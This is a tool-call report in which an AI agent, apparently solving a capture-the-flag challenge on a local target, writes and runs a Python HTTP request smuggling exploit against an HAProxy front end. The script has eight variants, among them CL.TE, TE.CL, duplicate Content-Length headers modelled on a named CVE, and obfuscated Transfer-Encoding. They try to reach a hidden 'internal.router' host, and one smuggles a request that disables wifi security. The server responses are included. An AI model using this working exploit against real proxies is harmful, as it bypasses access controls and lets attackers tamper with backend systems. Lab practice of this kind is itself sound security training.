# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-16
- **Call ID**: 3JG1g9e6FDBSJUiWqPyeFFi1zjM

## Parameters

Parameter generation took **86.03s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "bash",
  "params": {
    "timeout": 120
  }
}
```

<|TOOL_PARAM_command_q62n4|>
cat > /tmp/h16_boundary_smuggle.py << 'PYEOF'
import socket, re, time

TARGET = ("127.0.0.1", 32852)

def recv_t(sock, dur):
    sock.settimeout(0.3)
    data = b""
    end = time.time() + dur
    while time.time() < end:
        try:
            c = sock.recv(8192)
            if not c:
                break
            data += c
        except socket.timeout:
            continue
        except:
            break
    return data

def login_ka():
    s = socket.create_connection(TARGET, timeout=5)
    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    body = b"username=test&password=test"
    req = b"POST /login HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 27\r\nConnection: keep-alive\r\n\r\n" + body
    s.sendall(req)
    r = recv_t(s, 2)
    m = re.search(rb"Set-Cookie:\s*(session=[^;\r\n]+)", r)
    return s, (m.group(1).decode() if m else None), r

KNOWN_CLS = {"3090","3170","207","4115","5040","5293","734","7764","153","199","452","265","300","3090"}

def analyze(data, label):
    d = data.decode("latin-1", errors="replace")
    sts = re.findall(r"HTTP/1\.[01] (\d{3})", d)
    cls = re.findall(r"Content-Length:\s*(\d+)", d)
    flags = re.findall(r"flag\{[^}]+\}", d, re.I)
    unknown_cl = [c for c in cls if c not in KNOWN_CLS]
    print(f"  {label}: total={len(data)}B statuses={sts} CLs={cls}")
    if flags:
        print(f"    [!!!] FLAG: {flags}")
    if unknown_cl:
        print(f"    [!!!] UNKNOWN CL (non-standard): {unknown_cl}")
    for i, block in enumerate(re.split(r"(?=HTTP/1\.[01] \d{3})", d)):
        if not block.startswith("HTTP"): continue
        hdr_end = block.find("\r\n\r\n")
        hdrs = block[:hdr_end] if hdr_end > 0 else block[:200]
        print(f"    [resp {i}] {hdrs[:200]}")
    return sts, cls, flags

print("=" * 60)
print("H16: CLIENT->HAProxy Boundary Smuggling with Host:internal.router")
print("=" * 60)

# Variant 1: CL.TE smuggling, smuggled request has Host:internal.router GET /
print("\n[V1] CL.TE: smuggled GET / with Host: internal.router")
sock, cookie, _ = login_ka()
if not cookie:
    print("  LOGIN FAILED - cannot proceed")
else:
    smug = b"GET / HTTP/1.1\r\nHost: internal.router\r\nConnection: keep-alive\r\n\r\n"
    outer_body = b"0\r\n\r\n" + smug
    outer = (b"POST / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nTransfer-Encoding: chunked\r\nContent-Length: "
             + str(len(outer_body)).encode() + b"\r\nConnection: keep-alive\r\n\r\n" + outer_body)
    sock.sendall(outer)
    time.sleep(0.5)
    data = recv_t(sock, 4)
    analyze(data, "V1-CL.TE-GET-internal.router")
    sock.close()

# Variant 2: CL.TE smuggling, smuggled GET /devices/wifi_chipset/status Host:internal.router
print("\n[V2] CL.TE: smuggled GET /devices/wifi_chipset/status Host:internal.router")
sock, cookie, _ = login_ka()
if not cookie:
    print("  LOGIN FAILED")
else:
    smug = b"GET /devices/wifi_chipset/status HTTP/1.1\r\nHost: internal.router\r\nConnection: keep-alive\r\n\r\n"
    outer_body = b"0\r\n\r\n" + smug
    outer = (b"POST / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nTransfer-Encoding: chunked\r\nContent-Length: "
             + str(len(outer_body)).encode() + b"\r\nConnection: keep-alive\r\n\r\n" + outer_body)
    sock.sendall(outer)
    time.sleep(0.5)
    data = recv_t(sock, 4)
    analyze(data, "V2-CL.TE-GET-wifistatus-internal")
    sock.close()

# Variant 3: TE.CL (CL=0) smuggling with Host:internal.router
print("\n[V3] TE.CL(CL=0): smuggled GET / Host:internal.router")
sock, cookie, _ = login_ka()
if not cookie:
    print("  LOGIN FAILED")
else:
    smug = b"GET / HTTP/1.1\r\nHost: internal.router\r\nConnection: keep-alive\r\n\r\n"
    outer = (b"POST / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nTransfer-Encoding: chunked\r\nContent-Length: 0\r\nConnection: keep-alive\r\n\r\n0\r\n\r\n"
             + smug)
    sock.sendall(outer)
    time.sleep(0.5)
    data = recv_t(sock, 4)
    analyze(data, "V3-TE.CL-0-GET-internal.router")
    sock.close()

# Variant 4: Multiple CL headers (CVE-2020-11100 style) - first CL large, second CL=0
print("\n[V4] Multiple CL headers: CL:6 vs CL:0 (HAProxy vs backend disagreement)")
sock, cookie, _ = login_ka()
if not cookie:
    print("  LOGIN FAILED")
else:
    smug = b"GET / HTTP/1.1\r\nHost: internal.router\r\nConnection: keep-alive\r\n\r\n"
    # Send: POST / HTTP/1.1 with Content-Length: 6 AND Content-Length: 0
    # If HAProxy takes first (6) and backend takes last (0), bytes after 0-length body become smuggled request
    outer_body = b"x\r\n0\r\n\r\n" + smug
    outer = (b"POST / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nContent-Length: 11\r\nContent-Length: 0\r\nConnection: keep-alive\r\n\r\n"
             + outer_body)
    sock.sendall(outer)
    time.sleep(0.5)
    data = recv_t(sock, 4)
    analyze(data, "V4-MultiCL")
    sock.close()

# Variant 5: Invalid Transfer-Encoding that HAProxy ignores but backend respects
print("\n[V5] TE obfuscation: 'Transfer-Encoding: xchunked' + CL mismatch")
sock, cookie, _ = login_ka()
if not cookie:
    print("  LOGIN FAILED")
else:
    # If HAProxy ignores invalid TE and uses CL, while backend respects TE...
    smug = b"GET / HTTP/1.1\r\nHost: internal.router\r\nConnection: keep-alive\r\n\r\n"
    outer_body = b"0\r\n\r\n" + smug
    # Use CL that covers chunked terminator but not smuggled part
    real_body = b"0\r\n\r\n"
    outer = (b"POST / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nContent-Length: "
             + str(len(outer_body)).encode()
             + b"\r\nTransfer-Encoding: xchunked\r\nConnection: keep-alive\r\n\r\n" + outer_body)
    sock.sendall(outer)
    time.sleep(0.5)
    data = recv_t(sock, 4)
    analyze(data, "V5-TE-obfuscation")
    sock.close()

# Variant 6: HEADERS smuggling via Connection: close + pipeline
print("\n[V6] HTTP/1.0 pipeline: two requests on same connection, second has Host:internal.router")
sock, cookie, _ = login_ka()
if not cookie:
    print("  LOGIN FAILED")
else:
    # HTTP/1.0 doesn't have keep-alive by default, but with Connection:keep-alive it does
    # Send HTTP/1.0 with Connection:keep-alive, then second request on same TCP
    req1 = b"GET / HTTP/1.0\r\nConnection: keep-alive\r\nHost: 127.0.0.1:32852\r\n\r\n"
    req2 = b"GET / HTTP/1.0\r\nConnection: keep-alive\r\nHost: internal.router\r\n\r\n"
    sock.sendall(req1 + req2)
    time.sleep(1)
    data = recv_t(sock, 4)
    analyze(data, "V6-HTTP1.0-pipeline-internal")
    sock.close()

# Variant 7: CL.TE with smuggled request containing X-Forwarded-Prefix or path manipulation
print("\n[V7] CL.TE: smuggled GET / with Host:internal.router + X-Custom-Flag: yes")
sock, cookie, _ = login_ka()
if not cookie:
    print("  LOGIN FAILED")
else:
    smug = b"GET /flag HTTP/1.1\r\nHost: internal.router\r\nX-Test: proof\r\nConnection: keep-alive\r\n\r\n"
    outer_body = b"0\r\n\r\n" + smug
    outer = (b"POST / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nTransfer-Encoding: chunked\r\nContent-Length: "
             + str(len(outer_body)).encode() + b"\r\nConnection: keep-alive\r\n\r\n" + outer_body)
    sock.sendall(outer)
    time.sleep(0.5)
    data = recv_t(sock, 4)
    analyze(data, "V7-CL.TE-GET-flag-internal")
    sock.close()

# Variant 8: Post-login smuggled request with valid session AND Host:internal.router
print("\n[V8] CL.TE: smuggled POST /wifi_settings with Host:internal.router + valid cookie")
sock, cookie, _ = login_ka()
if not cookie:
    print("  LOGIN FAILED")
else:
    smug = (f"POST /wifi_settings HTTP/1.1\r\nHost: internal.router\r\nCookie: {cookie}\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\nContent-Length: 23\r\nConnection: keep-alive\r\n\r\n"
            f"ssid=TEST&security=None").encode()
    outer_body = b"0\r\n\r\n" + smug
    outer = (b"POST / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nTransfer-Encoding: chunked\r\nContent-Length: "
             + str(len(outer_body)).encode() + b"\r\nConnection: keep-alive\r\n\r\n" + outer_body)
    sock.sendall(outer)
    time.sleep(0.5)
    data = recv_t(sock, 4)
    analyze(data, "V8-CL.TE-POST-wifi-internal.cookie")
    sock.close()

print("\n" + "=" * 60)
print("[DONE] All variants tested. Non-standard CL or flag found = HAProxy internal routing triggered.")
print("=" * 60)
PYEOF
python3 /tmp/h16_boundary_smuggle.py
<|TOOL_PARAM_command_END_q62n4|>
``````````

### Parsed Parameters (YAML)

``````````yaml
command: |-
    cat > /tmp/h16_boundary_smuggle.py << 'PYEOF'
    import socket, re, time

    TARGET = ("127.0.0.1", 32852)

    def recv_t(sock, dur):
        sock.settimeout(0.3)
        data = b""
        end = time.time() + dur
        while time.time() < end:
            try:
                c = sock.recv(8192)
                if not c:
                    break
                data += c
            except socket.timeout:
                continue
            except:
                break
        return data

    def login_ka():
        s = socket.create_connection(TARGET, timeout=5)
        s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        body = b"username=test&password=test"
        req = b"POST /login HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 27\r\nConnection: keep-alive\r\n\r\n" + body
        s.sendall(req)
        r = recv_t(s, 2)
        m = re.search(rb"Set-Cookie:\s*(session=[^;\r\n]+)", r)
        return s, (m.group(1).decode() if m else None), r

    KNOWN_CLS = {"3090","3170","207","4115","5040","5293","734","7764","153","199","452","265","300","3090"}

    def analyze(data, label):
        d = data.decode("latin-1", errors="replace")
        sts = re.findall(r"HTTP/1\.[01] (\d{3})", d)
        cls = re.findall(r"Content-Length:\s*(\d+)", d)
        flags = re.findall(r"flag\{[^}]+\}", d, re.I)
        unknown_cl = [c for c in cls if c not in KNOWN_CLS]
        print(f"  {label}: total={len(data)}B statuses={sts} CLs={cls}")
        if flags:
            print(f"    [!!!] FLAG: {flags}")
        if unknown_cl:
            print(f"    [!!!] UNKNOWN CL (non-standard): {unknown_cl}")
        for i, block in enumerate(re.split(r"(?=HTTP/1\.[01] \d{3})", d)):
            if not block.startswith("HTTP"): continue
            hdr_end = block.find("\r\n\r\n")
            hdrs = block[:hdr_end] if hdr_end > 0 else block[:200]
            print(f"    [resp {i}] {hdrs[:200]}")
        return sts, cls, flags

    print("=" * 60)
    print("H16: CLIENT->HAProxy Boundary Smuggling with Host:internal.router")
    print("=" * 60)

    # Variant 1: CL.TE smuggling, smuggled request has Host:internal.router GET /
    print("\n[V1] CL.TE: smuggled GET / with Host: internal.router")
    sock, cookie, _ = login_ka()
    if not cookie:
        print("  LOGIN FAILED - cannot proceed")
    else:
        smug = b"GET / HTTP/1.1\r\nHost: internal.router\r\nConnection: keep-alive\r\n\r\n"
        outer_body = b"0\r\n\r\n" + smug
        outer = (b"POST / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nTransfer-Encoding: chunked\r\nContent-Length: "
                 + str(len(outer_body)).encode() + b"\r\nConnection: keep-alive\r\n\r\n" + outer_body)
        sock.sendall(outer)
        time.sleep(0.5)
        data = recv_t(sock, 4)
        analyze(data, "V1-CL.TE-GET-internal.router")
        sock.close()

    # Variant 2: CL.TE smuggling, smuggled GET /devices/wifi_chipset/status Host:internal.router
    print("\n[V2] CL.TE: smuggled GET /devices/wifi_chipset/status Host:internal.router")
    sock, cookie, _ = login_ka()
    if not cookie:
        print("  LOGIN FAILED")
    else:
        smug = b"GET /devices/wifi_chipset/status HTTP/1.1\r\nHost: internal.router\r\nConnection: keep-alive\r\n\r\n"
        outer_body = b"0\r\n\r\n" + smug
        outer = (b"POST / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nTransfer-Encoding: chunked\r\nContent-Length: "
                 + str(len(outer_body)).encode() + b"\r\nConnection: keep-alive\r\n\r\n" + outer_body)
        sock.sendall(outer)
        time.sleep(0.5)
        data = recv_t(sock, 4)
        analyze(data, "V2-CL.TE-GET-wifistatus-internal")
        sock.close()

    # Variant 3: TE.CL (CL=0) smuggling with Host:internal.router
    print("\n[V3] TE.CL(CL=0): smuggled GET / Host:internal.router")
    sock, cookie, _ = login_ka()
    if not cookie:
        print("  LOGIN FAILED")
    else:
        smug = b"GET / HTTP/1.1\r\nHost: internal.router\r\nConnection: keep-alive\r\n\r\n"
        outer = (b"POST / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nTransfer-Encoding: chunked\r\nContent-Length: 0\r\nConnection: keep-alive\r\n\r\n0\r\n\r\n"
                 + smug)
        sock.sendall(outer)
        time.sleep(0.5)
        data = recv_t(sock, 4)
        analyze(data, "V3-TE.CL-0-GET-internal.router")
        sock.close()

    # Variant 4: Multiple CL headers (CVE-2020-11100 style) - first CL large, second CL=0
    print("\n[V4] Multiple CL headers: CL:6 vs CL:0 (HAProxy vs backend disagreement)")
    sock, cookie, _ = login_ka()
    if not cookie:
        print("  LOGIN FAILED")
    else:
        smug = b"GET / HTTP/1.1\r\nHost: internal.router\r\nConnection: keep-alive\r\n\r\n"
        # Send: POST / HTTP/1.1 with Content-Length: 6 AND Content-Length: 0
        # If HAProxy takes first (6) and backend takes last (0), bytes after 0-length body become smuggled request
        outer_body = b"x\r\n0\r\n\r\n" + smug
        outer = (b"POST / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nContent-Length: 11\r\nContent-Length: 0\r\nConnection: keep-alive\r\n\r\n"
                 + outer_body)
        sock.sendall(outer)
        time.sleep(0.5)
        data = recv_t(sock, 4)
        analyze(data, "V4-MultiCL")
        sock.close()

    # Variant 5: Invalid Transfer-Encoding that HAProxy ignores but backend respects
    print("\n[V5] TE obfuscation: 'Transfer-Encoding: xchunked' + CL mismatch")
    sock, cookie, _ = login_ka()
    if not cookie:
        print("  LOGIN FAILED")
    else:
        # If HAProxy ignores invalid TE and uses CL, while backend respects TE...
        smug = b"GET / HTTP/1.1\r\nHost: internal.router\r\nConnection: keep-alive\r\n\r\n"
        outer_body = b"0\r\n\r\n" + smug
        # Use CL that covers chunked terminator but not smuggled part
        real_body = b"0\r\n\r\n"
        outer = (b"POST / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nContent-Length: "
                 + str(len(outer_body)).encode()
                 + b"\r\nTransfer-Encoding: xchunked\r\nConnection: keep-alive\r\n\r\n" + outer_body)
        sock.sendall(outer)
        time.sleep(0.5)
        data = recv_t(sock, 4)
        analyze(data, "V5-TE-obfuscation")
        sock.close()

    # Variant 6: HEADERS smuggling via Connection: close + pipeline
    print("\n[V6] HTTP/1.0 pipeline: two requests on same connection, second has Host:internal.router")
    sock, cookie, _ = login_ka()
    if not cookie:
        print("  LOGIN FAILED")
    else:
        # HTTP/1.0 doesn't have keep-alive by default, but with Connection:keep-alive it does
        # Send HTTP/1.0 with Connection:keep-alive, then second request on same TCP
        req1 = b"GET / HTTP/1.0\r\nConnection: keep-alive\r\nHost: 127.0.0.1:32852\r\n\r\n"
        req2 = b"GET / HTTP/1.0\r\nConnection: keep-alive\r\nHost: internal.router\r\n\r\n"
        sock.sendall(req1 + req2)
        time.sleep(1)
        data = recv_t(sock, 4)
        analyze(data, "V6-HTTP1.0-pipeline-internal")
        sock.close()

    # Variant 7: CL.TE with smuggled request containing X-Forwarded-Prefix or path manipulation
    print("\n[V7] CL.TE: smuggled GET / with Host:internal.router + X-Custom-Flag: yes")
    sock, cookie, _ = login_ka()
    if not cookie:
        print("  LOGIN FAILED")
    else:
        smug = b"GET /flag HTTP/1.1\r\nHost: internal.router\r\nX-Test: proof\r\nConnection: keep-alive\r\n\r\n"
        outer_body = b"0\r\n\r\n" + smug
        outer = (b"POST / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nTransfer-Encoding: chunked\r\nContent-Length: "
                 + str(len(outer_body)).encode() + b"\r\nConnection: keep-alive\r\n\r\n" + outer_body)
        sock.sendall(outer)
        time.sleep(0.5)
        data = recv_t(sock, 4)
        analyze(data, "V7-CL.TE-GET-flag-internal")
        sock.close()

    # Variant 8: Post-login smuggled request with valid session AND Host:internal.router
    print("\n[V8] CL.TE: smuggled POST /wifi_settings with Host:internal.router + valid cookie")
    sock, cookie, _ = login_ka()
    if not cookie:
        print("  LOGIN FAILED")
    else:
        smug = (f"POST /wifi_settings HTTP/1.1\r\nHost: internal.router\r\nCookie: {cookie}\r\n"
                f"Content-Type: application/x-www-form-urlencoded\r\nContent-Length: 23\r\nConnection: keep-alive\r\n\r\n"
                f"ssid=TEST&security=None").encode()
        outer_body = b"0\r\n\r\n" + smug
        outer = (b"POST / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nTransfer-Encoding: chunked\r\nContent-Length: "
                 + str(len(outer_body)).encode() + b"\r\nConnection: keep-alive\r\n\r\n" + outer_body)
        sock.sendall(outer)
        time.sleep(0.5)
        data = recv_t(sock, 4)
        analyze(data, "V8-CL.TE-POST-wifi-internal.cookie")
        sock.close()

    print("\n" + "=" * 60)
    print("[DONE] All variants tested. Non-standard CL or flag found = HAProxy internal routing triggered.")
    print("=" * 60)
    PYEOF
    python3 /tmp/h16_boundary_smuggle.py
shell: ""
timeout: 120
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 120 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_2848103012.sh
[info] Stdout(stream):
============================================================
H16: CLIENT->HAProxy Boundary Smuggling with Host:internal.router
============================================================

[V1] CL.TE: smuggled GET / with Host: internal.router
  V1-CL.TE-GET-internal.router: total=842B statuses=['405', '302'] CLs=['153', '199']
    [resp 1] HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 04:13:12 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
    [resp 2] HTTP/1.1 302 FOUND
Date: Fri, 04 Dec 2026 04:13:12 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 199
Location: /login
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-

[V2] CL.TE: smuggled GET /devices/wifi_chipset/status Host:internal.router
  V2-CL.TE-GET-wifistatus-internal: total=836B statuses=['405', '404'] CLs=['153', '207']
    [resp 1] HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 04:13:19 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
    [resp 2] HTTP/1.1 404 NOT FOUND
Date: Fri, 04 Dec 2026 04:13:19 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 207
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/htm

[V3] TE.CL(CL=0): smuggled GET / Host:internal.router
  V3-TE.CL-0-GET-internal.router: total=842B statuses=['405', '302'] CLs=['153', '199']
    [resp 1] HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 04:13:26 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
    [resp 2] HTTP/1.1 302 FOUND
Date: Fri, 04 Dec 2026 04:13:26 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 199
Location: /login
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-

[V4] Multiple CL headers: CL:6 vs CL:0 (HAProxy vs backend disagreement)
  V4-MultiCL: total=389B statuses=['400'] CLs=['271']
    [!!!] UNKNOWN CL (non-standard): ['271']
    [resp 1] HTTP/1.1 400 Bad Request
Server: mitmproxy 6.0.2
Connection: close
Content-Length: 271
Content-Type: text/html

[V5] TE obfuscation: 'Transfer-Encoding: xchunked' + CL mismatch
  V5-TE-obfuscation: total=505B statuses=['400'] CLs=['342']
    [!!!] UNKNOWN CL (non-standard): ['342']
    [resp 1] HTTP/1.1 400 Bad Request
Date: Fri, 04 Dec 2026 04:13:36 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 342
Content-Type: text/html; charset=iso-8859-1

[V6] HTTP/1.0 pipeline: two requests on same connection, second has Host:internal.router
  V6-HTTP1.0-pipeline-internal: total=978B statuses=['302', '302'] CLs=['199', '199']
    [resp 1] HTTP/1.1 302 FOUND
Date: Fri, 04 Dec 2026 04:13:43 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 199
Location: /login
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Keep-Ali
    [resp 2] HTTP/1.1 302 FOUND
Date: Fri, 04 Dec 2026 04:13:43 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 199
Location: /login
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Keep-Ali

[V7] CL.TE: smuggled GET / with Host:internal.router + X-Custom-Flag: yes
  V7-CL.TE-GET-flag-internal: total=836B statuses=['405', '404'] CLs=['153', '207']
    [resp 1] HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 04:13:51 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
    [resp 2] HTTP/1.1 404 NOT FOUND
Date: Fri, 04 Dec 2026 04:13:51 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 207
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/htm

[V8] CL.TE: smuggled POST /wifi_settings with Host:internal.router + valid cookie
  V8-CL.TE-POST-wifi-internal.cookie: total=8539B statuses=['405', '200', '500'] CLs=['153', '7764', '734']
    [resp 1] HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 04:13:58 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
    [resp 2] HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:13:58 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 7764
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
    [resp 3] HTTP/1.1 500 INTERNAL SERVER ERROR
&lt; Date: Fri, 04 Dec 2026 04:13:58 GMT
&lt; Server: Apache/2.4.67 (Debian)
&lt; Content-Length: 734
&lt; Content-Type: text/plain
&lt; X-Forwarded-Host: internal.r

============================================================
[DONE] All variants tested. Non-standard CL or flag found = HAProxy internal routing triggered.
============================================================

[info] Execution completed in 52s
[info] [SLOW EXECUTION: 52s] Python script took a while to complete.
[info] [ADVICE] For large data processing, save results to files for reuse across tasks:
[info]   - Data files: df.to_csv('/tmp/<name>.csv', index=False)
[info]   - Analysis results: json.dump(results, open('/tmp/results.json','w'), default=str)
``````````

## STDERR

(empty)
